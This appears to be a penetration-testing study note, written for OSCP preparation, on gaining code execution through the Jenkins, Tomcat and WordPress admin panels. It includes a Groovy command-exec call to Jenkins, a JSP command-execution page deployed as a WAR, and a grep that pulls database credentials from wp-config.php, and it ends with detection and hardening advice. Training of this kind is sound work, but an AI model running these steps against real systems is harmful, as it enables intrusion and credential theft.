---
lang: en
title: "Jenkins, Tomcat, WordPress: when the admin panel runs code"
date: 2026-12-27 13:40:00 +0100
categories: [OSCP Notes, Web]
tags: [oscp, web, jenkins, tomcat, wordpress]
description: "On these applications, administrator access already means code execution. How to get in, what to use, what to clean up."
---

## When to use this

When a scan shows one of these three applications. They have one thing in common: running code is a **normal function** for the administrator. So the real question is how to become one.

## Quick commands

Identify the application and its version:

```bash
curl -sI http://10.10.10.10:8080/login | grep -i x-jenkins
curl -s http://10.10.10.10:8080/does-not-exist | grep -io 'apache tomcat/[0-9.]*'
wpscan --url http://10.10.10.10/ --enumerate vp,vt,u
```

## How it works

| | Where | Getting in | Running code |
|---|---|---|---|
| Jenkins | 8080 | open script console, reused password | script console, build job |
| Tomcat | 8080 | `/manager`, default password, `tomcat-users.xml` | deploying a WAR |
| WordPress | 80, 443 | vulnerable plugin, reused password | plugin or theme editor |

### Jenkins

The script console (`/script`) runs Groovy with the rights of the service:

```groovy
println "id".execute().text
```

From the command line, with an API token:

```bash
curl -s -u 'admin:<API_TOKEN>' --data-urlencode 'script=println "id".execute().text' \
  http://10.10.10.10:8080/scriptText
```

Also look at the build history and job settings: passwords are often left there. The secrets stored by Jenkins can be decrypted by the server itself, so by anyone who has the console. That is often what leads to the rest of the network.

### Tomcat

The `manager-gui` role gives the web page, `manager-script` the text interface below. An account may have only one of the two. A minimal page, `check.jsp`:

```jsp
<%= new java.util.Scanner(Runtime.getRuntime().exec("id").getInputStream()).useDelimiter("\\A").next() %>
```

Package, deploy, call, then remove:

```bash
mkdir app && cp check.jsp app/ && (cd app && jar -cf ../check.war *)
curl -u 'deployer:password' -T check.war 'http://10.10.10.10:8080/manager/text/deploy?path=/check'
curl http://10.10.10.10:8080/check/check.jsp
curl -u 'deployer:password' 'http://10.10.10.10:8080/manager/text/undeploy?path=/check'
```

By default, `/manager` only answers locally on recent versions. A 403 without a password prompt means this, not a wrong password.

### WordPress

The core is rarely the problem: look at the plugins. `wpscan` needs a free API key to show known vulnerabilities. As administrator, a plugin can contain PHP code, unless `DISALLOW_FILE_MODS` is set.

After getting a shell, the configuration file gives the database password:

```bash
grep -E "DB_(NAME|USER|PASSWORD|HOST)" /var/www/html/wp-config.php
```

## Common mistakes

- **Launching a dictionary attack first.** Try the default passwords and those already found, then look for the configuration file.
- **Editing the active theme.** One syntax error and the site is down. Use an inactive theme, or a separate plugin.
- **Forgetting the user.** These services rarely run as root. This is a first access, not the end.
- **Leaving the WAR, the plugin or the job in place.** Anyone could use it.

## Detection and mitigation

- Never expose these interfaces to the internet, and restrict them by network and multi-factor authentication.
- Jenkins: no rights for anonymous users, builds on separate agents, secrets limited to the jobs that need them.
- Tomcat: remove `/manager` if it is not used, otherwise one named account with a single role.
- WordPress: update plugins, delete unused ones, set `DISALLOW_FILE_MODS`.
- Alert on access to `/script`, on WAR deployments, on new PHP files, and on a shell started by Java or PHP.

## References

- [Jenkins: script console](https://www.jenkins.io/doc/book/managing/script-console/)
- [Tomcat: manager](https://tomcat.apache.org/tomcat-10.1-doc/manager-howto.html)
- [WordPress: hardening](https://developer.wordpress.org/advanced-administration/security/hardening/)
